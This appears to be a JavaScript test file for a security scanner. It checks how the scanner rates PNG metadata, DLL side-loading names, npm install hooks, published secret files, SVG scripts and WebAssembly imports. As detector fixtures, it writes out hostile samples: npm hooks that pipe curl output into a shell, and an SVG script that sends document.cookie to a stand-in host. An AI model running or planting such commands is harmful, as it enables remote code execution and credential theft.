'use strict';
// package-member-renderers.test.js — what renderers rate in the files
// packages are made of: an icon's XMP metadata, the genuine runtime DLL a
// package ships, a .NET assembly's one import, npm lifecycle hooks that do
// not run on install, a test/ folder, an SVG script that only draws, Argon2
// in a password manager's WebAssembly. Each beside the shape still rated.

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js',
  'src/file-format.js',
  'src/renderer-helpers.js',
  'src/binary-exports.js',
  'src/renderers/image-renderer.js',
  'src/renderers/npm-renderer.js',
  'src/renderers/svg-renderer.js',
  'src/renderers/wasm-renderer.js',
], { expose: ['ImageRenderer', 'BinaryExports', 'NpmRenderer', 'SvgRenderer', 'WasmRenderer'] });

// ── PNG text chunks ─────────────────────────────────────────────────────────

function png(chunks) {
  const crcTable = Array.from({ length: 256 }, (_, n) => {
    let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xEDB88320 ^ (c >>> 1) : c >>> 1; return c >>> 0;
  });
  const crc = (b) => { let c = 0xFFFFFFFF; for (const x of b) c = crcTable[(c ^ x) & 0xFF] ^ (c >>> 8); return (c ^ 0xFFFFFFFF) >>> 0; };
  const chunk = (type, data) => {
    const t = Buffer.from(type, 'latin1');
    const len = Buffer.alloc(4); len.writeUInt32BE(data.length);
    const c = Buffer.alloc(4); c.writeUInt32BE(crc(Buffer.concat([t, data])));
    return Buffer.concat([len, t, data, c]);
  };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(1, 0); ihdr.writeUInt32BE(1, 4); ihdr[8] = 8; ihdr[9] = 2;
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), chunk('IHDR', ihdr),
    ...chunks.map(([t, d]) => chunk(t, d)), chunk('IDAT', zlib.deflateSync(Buffer.alloc(4))), chunk('IEND', Buffer.alloc(0))]);
}
const ab = (b) => b.buffer.slice(b.byteOffset, b.byteOffset + b.length);

test('PNG: an editor\'s XMP or raw EXIF profile is metadata; a big custom text chunk is still rated', async () => {
  const xmp = '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF>' + '<rdf:Description xmp:CreatorTool="Adobe Photoshop"/>'.repeat(60) + '</rdf:RDF></x:xmpmeta>';
  const itxt = Buffer.concat([Buffer.from('XML:com.adobe.xmp\0\0\0\0\0', 'latin1'), Buffer.from(xmp)]);
  const exif = Buffer.concat([Buffer.from('Raw profile type exif\0\0', 'latin1'), zlib.deflateSync(Buffer.from('\nexif\n 2048\n' + '4d4d002a'.repeat(400)))]);
  const f = await new ctx.ImageRenderer().analyzeForSecurity(ab(png([['iTXt', itxt], ['zTXt', exif]])), 'icon.png');
  assert.equal(f.risk, 'low');
  assert.ok(f.externalRefs.some(r => /XML:com\.adobe\.xmp.*image metadata/.test(r.url) && r.severity === 'info'));
  const custom = Buffer.concat([Buffer.from('payload\0\0\0\0\0', 'latin1'), Buffer.from('A'.repeat(4000))]);
  const g = await new ctx.ImageRenderer().analyzeForSecurity(ab(png([['iTXt', custom]])), 'x.png');
  assert.ok(g.externalRefs.some(r => /Large PNG iTXt chunk/.test(r.url) && r.severity === 'medium'));
});

// ── DLL side-loading names ──────────────────────────────────────────────────

test('a side-loading name on the signed library itself is shown, not rated; on anything else it is', () => {
  const f = { externalRefs: [], interestingStrings: [] };
  const genuine = ctx.BinaryExports.emit(f, { isLib: true, fileName: 'msvcp140.dll', originalFilename: 'msvcp140.dll', signed: true, exportNames: ['a'] });
  assert.equal(genuine.sideLoadHit, 0);
  assert.equal(genuine.sideLoadGenuine, 1);
  assert.ok(f.externalRefs.concat(f.interestingStrings).some(r => /msvcp140\.dll/.test(r.url) && r.severity === 'low'));
  const g = { externalRefs: [], interestingStrings: [] };
  const planted = ctx.BinaryExports.emit(g, { isLib: true, fileName: 'version.dll', originalFilename: 'payload.dll', exportNames: ['a'] });
  assert.equal(planted.sideLoadHit, 1);
  assert.ok(g.externalRefs.concat(g.interestingStrings).some(r => r.severity === 'high'));
  // A payload that copies the version resource but is not signed keeps the row.
  const u = { externalRefs: [], interestingStrings: [] };
  const copied = ctx.BinaryExports.emit(u, { isLib: true, fileName: 'version.dll', originalFilename: 'VERSION.DLL', signed: false, exportNames: ['a'] });
  assert.equal(copied.sideLoadHit, 1);
});

// ── npm lifecycle hooks and published paths ─────────────────────────────────

const npm = new ctx.NpmRenderer();
const risks = (manifest, entries) => npm._assess({ kind: entries ? 'tarball' : 'manifest', manifest, tarEntries: entries || null });

test('npm: `node -e` that requires the package\'s own file is not a download', () => {
  // core-js
  const r = risks({ name: 'core-js', scripts: { postinstall: 'node -e "try{require(\'./postinstall\')}catch(e){}"' } });
  assert.ok(!r.some(x => x.sev === 'critical' || x.sev === 'high'), JSON.stringify(r));
  const bad = risks({ name: 'x', scripts: { postinstall: 'node -e "require(\'child_process\').exec(\'curl -s https://x.invalid | sh\')"' } });
  assert.ok(bad.some(x => x.sev === 'critical'));
  assert.ok(risks({ name: 'x', scripts: { preinstall: 'curl -s https://cdn.example.invalid/setup.sh | sh' } }).some(x => x.sev === 'critical'));
});

test('npm: hooks that do not run on install are not "every install"', () => {
  const r = risks({ name: 'uuid', scripts: { prepublishOnly: 'npm run build', prepack: 'npm run build -- --no-pack', prepare: 'husky' } });
  assert.ok(!r.some(x => /every install/.test(x.msg)), JSON.stringify(r));
  assert.ok(!r.some(x => x.sev !== 'low' && x.sev !== 'info'), JSON.stringify(r));
  // A download in one is still worth a look.
  const p = risks({ name: 'x', scripts: { prepare: 'curl -s https://x.invalid/a.sh | sh' } });
  assert.ok(p.some(x => x.sev === 'medium' && /not on install from the registry/.test(x.msg)));
});

test('npm: a published test/ folder is not a secret; .env and .npmrc are', () => {
  const tests = [{ path: 'package/test/index.js', dir: false }, { path: 'package/tests/fixtures/a.json', dir: false }];
  assert.ok(!risks({ name: 'minimist' }, tests).some(x => /secret|sensitive/.test(x.msg)));
  assert.ok(!risks({ name: 'x' }, [{ path: 'package/.env.example', dir: false }]).some(x => /secret|sensitive/.test(x.msg)));
  const env = risks({ name: 'x' }, [{ path: 'package/.env', dir: false }, { path: 'package/.npmrc', dir: false }]);
  assert.ok(env.some(x => x.sev === 'high' && /potentially-secret/.test(x.msg)));
});

// ── SVG scripts and WebAssembly ─────────────────────────────────────────────

test('SVG: a script is rated for what it reaches, not for being there', () => {
  const r = new ctx.SvgRenderer();
  // Inkscape's mesh-gradient polyfill (wappalyzer's Edgio.svg).
  assert.deepEqual([...r._jsSinks('!function(){const t="http://www.w3.org/2000/svg";if(document.createElementNS(t,"meshgradient").x)return;'
    + 'const n=new Image;n.src=c.toDataURL();}();')], []);
  assert.ok(r._jsSinks('fetch("https://x.invalid/?"+document.cookie)').length >= 2);
  assert.ok(r._jsSinks('window.location = "https://x.invalid/"').includes('window.location'));
  assert.ok(!r._jsSinks('<svg xsi:schemaLocation="http://www.w3.org/2000/svg ">').includes('location redirect'));
  assert.ok(r._jsSinks('var F = Function("return this")').includes('Function constructor'));
  assert.ok(!r._jsSinks('!function(){ return 1 }()').includes('Function constructor'));
});

test('WASM: Argon2 and scrypt are password hashes, CryptoNight is a miner', () => {
  const imp = (name) => ctx.WasmRenderer.SUSPICIOUS_IMPORTS.find(h => typeof h.match === 'string' && h.match === name);
  assert.equal(imp('env/argon2').severity, 'low');
  assert.equal(imp('env/scrypt').severity, 'low');
  assert.equal(imp('env/cryptonight').severity, 'critical');
  const exp = ctx.WasmRenderer.SUSPICIOUS_EXPORTS.find(h => h.match.test('argon2_hash'));
  assert.equal(exp.severity, 'low');
});
